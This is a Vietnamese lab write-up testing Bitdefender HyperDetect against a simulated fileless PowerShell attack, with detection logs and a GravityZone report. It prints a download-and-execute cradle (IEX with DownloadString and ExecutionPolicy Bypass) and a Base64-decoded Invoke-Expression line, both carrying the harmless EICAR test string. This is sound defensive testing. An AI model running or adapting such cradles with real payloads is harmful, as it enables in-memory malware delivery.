# THỰC HIỆN KỊCH BẢN 5: HYPERDETECT & FILELESS ATTACK

Xem lại [Kịch bản 5](../README.md#5-kịch-bản-5-hyperdetect---ngăn-chặn-mã-độc-zero-day-fileless-attack) nếu cần.

## Kiểm tra môi trường

* Máy Victim (`DESKTOP-HNF9EC5`, IP `192.168.192.20`, tài khoản `victim`) đã cài `BEST` và được gán chính sách `Win10-Nguyen`.

* Policy `Win10-Nguyen` (`Antimalware` -> `Hyper Detect`): Bật `Hyper Detect`, đặt toàn bộ `Protection Level` ở mức `Aggressive`; thiết lập `Actions` với `Files: Move to quarantine` và `Network traffic: Block`.

![Policy HyperDetect](../../gallery/kb5_01_policy_hyperdetect.png)

## Thực hiện: Mô phỏng tấn công Fileless bằng PowerShell

* Trên máy Victim, mở `Windows PowerShell` bằng quyền `Run as administrator` và chạy lệnh mô phỏng tải, thực thi trực tiếp trên bộ nhớ RAM:

```powershell
powershell.exe -ExecutionPolicy Bypass -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('https://secure.eicar.org/eicar.com.txt')"
```

![PowerShell Blocked](../../gallery/kb5_02_powershell_blocked.png)

-> Tiến trình `powershell.exe` bị chặn ngay khi gọi thực thi với lỗi `Access is denied`.

* Tiếp tục chạy lệnh giải mã chuỗi Base64 và thực thi cục bộ trực tiếp trên RAM (không gọi qua mạng):

```powershell
$e = [Text.Encoding]::ASCII.GetString([Convert]::FromBase64String("WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=")); Invoke-Expression $e
```

-> Ngay khi chuỗi được giải mã trong bộ nhớ và thực thi bằng `Invoke-Expression`, Bitdefender phát hiện mã độc và lập tức đóng ngang tiến trình PowerShell.

## Kiểm tra Log và Báo cáo

* Kiểm tra trên Victim (`BEST` -> `Events`):

![BEST Events KB5](../../gallery/kb5_03_best_events.png)

Trên app `BEST`, 4 lớp bảo vệ phối hợp ghi nhận đầy đủ sự kiện chặn đối với `powershell.exe`:
- `Hyper Detect`: Phát hiện và chặn dòng lệnh nguy hại (`-ExecutionPolicy Bypass -NoProfile -Command "IEX ..."`).
- `AMSI (Antimalware Scan Interface)`: Quét và nhận diện chuỗi kiểm thử `EICAR-Test-File` trong bộ nhớ.
- `Advanced Threat Control`: Chặn và buộc dừng tiến trình `powershell.exe` khi phát hiện mã độc thực thi trong tiến trình.
- `On-Access scanning`: Chặn truy cập chuỗi Base64 trong tệp `ConsoleHost_history.txt`.

* Kiểm tra trên GravityZone Console:

Tạo 1 report mới với Type `HyperDetect Activity`:

![Report HyperDetect](../../gallery/kb5_04_report_hyperdetect.png)

Report ghi nhận chính xác tiến trình `powershell.exe` trên endpoint `DESKTOP-HNF9EC5`, phân loại `Attack type: Targeted attack`, mức `Detection level: Aggressive` và trạng thái `Blocked` (tổng 6 lượt phát hiện).

## Đánh giá kết quả

Đạt yêu cầu: `Hyper Detect` ở mức `Aggressive` kết hợp với `AMSI` và `Advanced Threat Control` chặn hiệu quả cả dòng lệnh tải mã độc trên mạng lẫn kịch bản giải mã chạy trực tiếp trong bộ nhớ RAM (Fileless Attack), đồng thời gửi đầy đủ báo cáo về Console.

Chi tiết hơn, xem [Video demo](Link đến Drive - sẽ cập nhật sau khi quay).

